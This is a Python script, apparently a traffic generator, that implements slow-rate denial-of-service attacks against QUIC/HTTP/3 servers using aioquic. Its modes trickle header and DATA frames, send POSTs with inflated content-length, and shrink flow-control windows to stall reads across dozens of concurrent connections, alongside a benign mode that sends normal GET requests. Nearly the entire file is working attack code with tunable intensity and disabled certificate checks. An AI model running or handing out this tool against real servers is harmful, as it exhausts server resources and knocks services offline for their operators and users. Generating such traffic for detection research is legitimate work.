#!/usr/bin/env python3
"""
Slow QUIC / HTTP/3 Attack & Benign Traffic Suite (using aioquic)

Vectors:
  - headers: opens HTTP/3 streams and trickles small stream frames slowly
  - body:    sends POST headers with large content-length and trickles DATA chunks
  - read:    requests /large.bin with tiny max_data / max_stream_data window (flow-control stall)
  - mixed:   combines headers, body, and read across concurrent QUIC connections
  - benign:  completes normal HTTP/3 GET requests at full speed (or rate-limited with --limit-rate)
"""
import argparse
import asyncio
import random
import ssl
import time

from aioquic.asyncio.client import connect
from aioquic.asyncio.protocol import QuicConnectionProtocol
from aioquic.h3.connection import H3_ALPN, H3Connection
from aioquic.quic.configuration import QuicConfiguration


class SlowH3Protocol(QuicConnectionProtocol):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.h3 = H3Connection(self._quic)


async def run_one_conn(host, port, mode, interval, chunk_min, chunk_max, win_min, win_max, burst_stall, duration):
    cfg = QuicConfiguration(is_client=True, alpn_protocols=H3_ALPN)
    cfg.verify_mode = ssl.CERT_NONE
    if mode == "read":
        # Variable QUIC flow-control window to stall server transmission
        win = random.randint(win_min, win_max)
        cfg.max_data = win
        cfg.max_stream_data = win

    deadline = time.time() + duration
    try:
        async with connect(host, port, configuration=cfg, create_protocol=SlowH3Protocol) as proto:
            h3 = proto.h3
            if mode == "benign":
                while time.time() < deadline:
                    sid = proto._quic.get_next_available_stream_id()
                    h3.send_headers(
                        stream_id=sid,
                        headers=[
                            (b":method", b"GET"),
                            (b":path", b"/"),
                            (b":scheme", b"https"),
                            (b":authority", host.encode()),
                        ],
                        end_stream=True,
                    )
                    proto.transmit()
                    await asyncio.sleep(max(interval, 0.01))
                return

            sid = proto._quic.get_next_available_stream_id()
            if mode == "read":
                h3.send_headers(
                    stream_id=sid,
                    headers=[
                        (b":method", b"GET"),
                        (b":path", b"/large.bin"),
                        (b":scheme", b"https"),
                        (b":authority", host.encode()),
                    ],
                    end_stream=True,
                )
                proto.transmit()
                while time.time() < deadline:
                    await asyncio.sleep(max(interval * random.uniform(0.5, 1.5), 0.05))
                return

            # headers / body: keep stream open and trickle variable-size DATA/headers chunks
            clen = str(random.randint(100000, 2000000)).encode()
            hdrs = [
                (b":method", b"POST" if mode == "body" else b"GET"),
                (b":path", f"/?{random.randint(1, 999999)}".encode()),
                (b":scheme", b"https"),
                (b":authority", host.encode()),
            ]
            if mode == "body":
                hdrs.append((b"content-length", clen))
            h3.send_headers(stream_id=sid, headers=hdrs, end_stream=False)
            if burst_stall and mode == "body":
                h3.send_data(stream_id=sid, data=(b"b" * random.randint(512, 1200)), end_stream=False)
            proto.transmit()

            while time.time() < deadline:
                sz = random.randint(chunk_min, chunk_max)
                h3.send_data(stream_id=sid, data=(b"q" * sz), end_stream=False)
                proto.transmit()
                await asyncio.sleep(max(interval * random.uniform(0.5, 1.5), 0.01))
    except Exception:
        pass


async def main_async(args):
    pool = ["headers", "body", "read"] if args.mode == "mixed" else [args.mode]
    tasks = []
    for i in range(args.sockets):
        m = random.choice(pool)
        tasks.append(
            asyncio.create_task(
                run_one_conn(
                    args.host, args.port, m, args.interval,
                    args.chunk_min, args.chunk_max, args.win_min, args.win_max,
                    args.burst_stall, args.duration,
                )
            )
        )
        if i % 10 == 0:
            await asyncio.sleep(0.05)
    await asyncio.gather(*tasks, return_exceptions=True)


def main():
    p = argparse.ArgumentParser(description="Slow QUIC / HTTP/3 Attack & Benign Suite")
    p.add_argument("host")
    p.add_argument("-p", "--port", type=int, default=4433)
    p.add_argument("-m", "--mode", choices=["headers", "body", "read", "mixed", "benign"], default="body")
    p.add_argument("-s", "--sockets", type=int, default=60)
    p.add_argument("-i", "--interval", type=float, default=1.0)
    p.add_argument("-d", "--duration", type=int, default=20)
    p.add_argument("--chunk-min", type=int, default=1)
    p.add_argument("--chunk-max", type=int, default=64)
    p.add_argument("--win-min", type=int, default=256)
    p.add_argument("--win-max", type=int, default=2048)
    p.add_argument("--burst-stall", action="store_true")
    args = p.parse_args()
    asyncio.run(main_async(args))


if __name__ == "__main__":
    main()
